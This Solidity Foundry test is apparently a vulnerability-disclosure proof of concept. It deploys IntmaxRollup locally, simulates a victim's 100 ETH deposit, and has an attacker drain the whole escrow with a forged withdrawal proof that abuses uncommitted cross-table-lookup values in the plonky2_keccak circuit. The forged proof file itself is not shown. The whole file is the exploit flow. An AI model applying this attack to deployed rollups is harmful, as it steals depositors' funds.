// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {BlobKZGVerifierExt} from "../src/BlobKZGVerifier.sol";
import {IPinnedMleVerifierV2} from "../src/IPinnedMleVerifierV2.sol";
import {PinnedMleVerifierV2} from "@mle/PinnedMleVerifierV2.sol";
import {FixtureLib} from "../script/FixtureLib.sol";
import {WithdrawNativeE2EBase} from "./WithdrawNativeE2EBase.sol";

/// @title End-to-End L1 Escrow Drain via Uncommitted `extra_looking_values` in `plonky2_keccak` CTL
/// @notice Deploys the real, unmodified `IntmaxRollup.sol`, `PinnedMleVerifierV2`, and
///         `MleVerifierV2` using the checked-in `lifecycle_validity_mle_config.json` and the
///         matching `--features authenticated-tail-receive` `forged_withdrawal_mle_config.json`
///         generated from unmodified commit `8a126b9584c7ec010b18515eb5615dba8fa643f4`.
///         Runs the honest finalize lifecycle, deposits 100 ETH from an innocent victim, and
///         drains 100% of rollup escrow to an unprivileged attacker in a single `withdrawNative`
///         call using `forged_uncommitted_ctl_withdrawal_mle.json`.
contract Plonky2KeccakUncommittedCtlDrainPoC is WithdrawNativeE2EBase {
    string constant POC_DATA_DIR =
        "/test/data/plonky2-keccak-uncommitted-ctl-extra-looking-values-forgery/";

    address constant ATTACKER = 0xDeaDbeefdEAdbeefdEadbEEFdeadbeEFdEaDbeeF;
    uint256 constant VICTIM_DEPOSIT = 100 ether;
    uint256 constant LIFECYCLE_DEPOSIT = 6;
    uint256 constant DRAIN_AMOUNT = VICTIM_DEPOSIT + LIFECYCLE_DEPOSIT;
    bytes32 constant DRAIN_NULLIFIER = bytes32(uint256(0x1337));

    function setUp() public override {
        string memory root = string.concat(vm.projectRoot(), "/test/data/");
        string memory pocRoot = string.concat(vm.projectRoot(), POC_DATA_DIR);
        lifecycleJson = vm.readFile(string.concat(root, "lifecycle.json"));
        payoutJson = vm.readFile(string.concat(root, "withdrawal_payout.json"));
        string memory validityConfigJson =
            vm.readFile(string.concat(root, "lifecycle_validity_mle_config.json"));
        string memory withdrawalConfigJson =
            vm.readFile(string.concat(pocRoot, "forged_withdrawal_mle_config.json"));
        fixturesReady = true;

        (, PinnedMleVerifierV2 validityAdapter) = FixtureLib.deployPinnedMleV2(validityConfigJson);
        (, PinnedMleVerifierV2 withdrawalAdapter) = FixtureLib.deployPinnedMleV2(withdrawalConfigJson);
        bytes32 genesis = vm.parseJsonBytes32(lifecycleJson, ".genesis_state_root");
        rollup = new IntmaxRollup(
            fraudTreasury,
            IPinnedMleVerifierV2(address(validityAdapter)),
            IPinnedMleVerifierV2(address(withdrawalAdapter)),
            genesis,
            0.1 ether,
            0.001 ether
        );
        rollup.setKzgVerifier(new BlobKZGVerifierExt());
        rollup.setBlockProducer(poster, true);
    }

    function _runLifecycleWithRealKzg() internal {
        string memory sidecarJson = vm.readFile(
            string.concat(vm.projectRoot(), POC_DATA_DIR, "kzg_sidecar.json")
        );
        bytes32[] memory blobHashes = vm.parseJsonBytes32Array(sidecarJson, ".versioned_hashes");
        bytes memory sidecars = vm.parseJsonBytes(sidecarJson, ".sidecars");

        vm.blobhashes(blobHashes);
        vm.deal(poster, 10 ether);
        bytes32 finalStateRoot = vm.parseJsonBytes32(lifecycleJson, ".final_state_root");
        bytes32 proofHash = vm.parseJsonBytes32(lifecycleJson, ".proof_hash");
        uint32 proofLength = uint32(vm.parseJsonUint(lifecycleJson, ".proof_length"));

        _registerChannel();
        _postRound(0, proofHash, proofLength, finalStateRoot);
        _depositFromFixture();
        _postRound(1, proofHash, proofLength, finalStateRoot);
        uint256 finalSubId = _postRound(2, proofHash, proofLength, finalStateRoot);

        bytes memory vproof = FixtureLib.parseCompactProofV2(_validityMleJson());
        rollup.attestProofData(finalSubId, vproof, sidecars);
        assertTrue(rollup.finalize(finalSubId, finalStateRoot, _parseVpis(), vproof), "finalize failed");
        assertEq(rollup.latestFinalizedStateRoot(), finalStateRoot, "finalized state root mismatch");
    }

    function test_uncommittedCtl_drainsIntmaxRollup() public {
        require(fixturesReady, "checked-in lifecycle/withdrawal fixtures required");

        // 1. Run the real honest lifecycle with real KZG attestation: registerChannel -> deposit(6) -> postBlock x3 -> attest -> finalize.
        _runLifecycleWithRealKzg();

        // 2. An innocent victim deposits 100 ETH into IntmaxRollup after the finalized block.
        address victim = makeAddr("innocentVictim");
        vm.deal(victim, VICTIM_DEPOSIT);
        vm.prank(victim);
        rollup.deposit{value: VICTIM_DEPOSIT}(bytes32(uint256(0xbeef)), 0, VICTIM_DEPOSIT, bytes32(0));

        assertEq(rollup.totalEscrowed(), DRAIN_AMOUNT, "escrow holds victim + lifecycle deposits");
        assertEq(ATTACKER.balance, 0, "attacker starts with 0 ETH");

        // 3. Attacker crafts a Withdrawal[] draining 100% of IntmaxRollup escrow (100 ETH + 6 wei).
        IntmaxRollup.Withdrawal[] memory drainWs = new IntmaxRollup.Withdrawal[](1);
        drainWs[0] = IntmaxRollup.Withdrawal({
            recipient: ATTACKER,
            tokenIndex: 0,
            amount: DRAIN_AMOUNT,
            nullifier: DRAIN_NULLIFIER,
            auxData: bytes32(0)
        });

        // 4. Load the forged wire-v3 compact MLE/WHIR proof generated against the matching
        //    --features authenticated-tail-receive withdrawal VK with zero constraint/gate/verifier changes.
        string memory forgedJson = vm.readFile(
            string.concat(
                vm.projectRoot(),
                POC_DATA_DIR,
                "forged_uncommitted_ctl_withdrawal_mle.json"
            )
        );
        bytes memory forgedCompactProof = FixtureLib.parseCompactProofV2(forgedJson);

        // 5. Submit as the unprivileged attacker to real IntmaxRollup.withdrawNative -> PinnedMleVerifierV2.
        uint256 gasBefore = gasleft();
        vm.prank(ATTACKER);
        rollup.withdrawNative(drainWs, ATTACKER, forgedCompactProof);
        emit log_named_uint("forged withdrawNative gas", gasBefore - gasleft());
        emit log_named_uint("forged compact proof bytes", forgedCompactProof.length);

        assertEq(rollup.totalEscrowed(), 0, "rollup escrow completely drained");
        assertEq(rollup.pendingWithdrawals(ATTACKER), DRAIN_AMOUNT, "attacker credited full escrow");

        // 6. Attacker pulls real ETH directly out of IntmaxRollup.
        vm.prank(ATTACKER);
        rollup.withdraw(DRAIN_AMOUNT);

        assertEq(ATTACKER.balance, DRAIN_AMOUNT, "attacker stole 100% of IntmaxRollup ETH escrow");
        assertEq(rollup.pendingWithdrawals(ATTACKER), 0, "pending cleared");
        assertEq(rollup.totalEscrowed(), 0, "escrow balance is 0 (only poster bonds remain)");
        assertEq(address(rollup).balance, 3 * STAKE, "only poster bonds remain in contract");
    }
}
